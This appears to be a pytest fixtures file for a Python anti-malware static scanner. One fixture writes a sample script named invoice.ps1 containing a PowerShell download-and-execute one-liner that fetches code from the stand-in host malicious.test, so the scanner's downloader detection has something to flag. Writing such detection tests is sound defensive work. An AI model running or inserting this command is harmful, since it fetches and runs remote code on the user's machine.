import pytest

from pyantiai.ioc import IocStore
from pyantiai.paths import DEFAULT_IOC_DIR, DEFAULT_RULES_FILE
from pyantiai.static_scan import StaticScanner

# A harmless script that matches the downloader heuristics (it is never executed).
SUSPICIOUS_SCRIPT = "IEX (New-Object Net.WebClient).DownloadString('http://malicious.test/a.ps1')\n"


@pytest.fixture
def scanner():
    return StaticScanner(IocStore(DEFAULT_IOC_DIR), DEFAULT_RULES_FILE)


@pytest.fixture
def state_dir(tmp_path):
    return tmp_path / "state"


@pytest.fixture
def suspicious_file(tmp_path):
    folder = tmp_path / "downloads"
    folder.mkdir()
    path = folder / "invoice.ps1"
    path.write_text(SUSPICIOUS_SCRIPT, encoding="utf-8")
    return path
